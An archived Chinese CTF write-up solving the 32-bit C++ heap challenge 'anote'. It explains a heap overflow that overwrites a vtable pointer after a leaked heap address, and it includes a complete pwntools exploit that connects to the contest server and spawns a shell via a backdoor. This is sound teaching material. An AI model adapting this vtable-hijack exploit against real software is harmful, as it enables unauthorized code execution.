---
title: 国赛 x 长城杯 初赛 - anote
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2025/03/16/anote
published_at: '2025-03-16'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- buffer overflow
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:dc13d0099d035840a35306a594b6016c709fd6fe8dc55cdeee49b3969d1c1c81
---

> **原文标题**：国赛 x 长城杯 初赛 - anote
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2025/03/16/anote>
> **发布日期**：2025-03-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件属性

| 属性 | 值 |
| --- | --- |
| Arch | i386 |
| RELRO | Partial |
| Canary | on |
| NX | on |
| PIE | off |
| strip | yes |

## 解题思路

32位菜单题，`add`不能输入内容，`edit`时可以溢出写(`0x28 > 0x1c`)，`show`会泄露堆地址。
由于是C++题，申请的堆块开头存在一个虚表，在edit完成时调用，可以通过溢出写覆盖虚表。
通过`show`泄露堆地址后，可以在堆上写一个虚表，并在其中写上程序中的后门地址，然后调用`edit`即可拿shell。

![](./images/01.webp)

![](./images/02.webp)

## EXPLOIT

```iseeu
from pwn import *
context.terminal = ['tmux','splitw','-h']
GOLD_TEXT = lambda x: f'\x1b[33m{x}\x1b[0m'
EXE = './anote'

def payload(lo: int):
    global sh
    if lo:
        sh = process(EXE)
        if lo & 2:
            gdb.attach(sh)
    else:
        sh = remote('101.200.198.105', 22673)

    def add():
        sh.sendlineafter(b'ice>>', b'1')

    def show(idx: int) -> int:
        sh.sendlineafter(b'ice>>', b'2')
        sh.sendlineafter(b'index', str(idx).encode())
        sh.recvuntil(b'gift: ')
        return int(sh.recvline(), 16)

    def edit(idx: int, size: int, buf: bytes):
        sh.sendlineafter(b'ice>>', b'3')
        sh.sendlineafter(b'index', str(idx).encode())
        sh.sendlineafter(b'len', str(size).encode())
        sh.sendlineafter(b'content', buf)

    add()
    add()
    heap = show(0)
    backdoor = 0x80489ce
    success(GOLD_TEXT(f"Leak heap: {heap:#x}"))
    edit(0, 0x1c, p32(backdoor) + b'0'*0x10 + p32(0x21) + p32(heap + 8))
    edit(1, 0, b'x')

    sh.clean()
    sh.interactive()
    sh.close()
```

![](./images/03.webp)
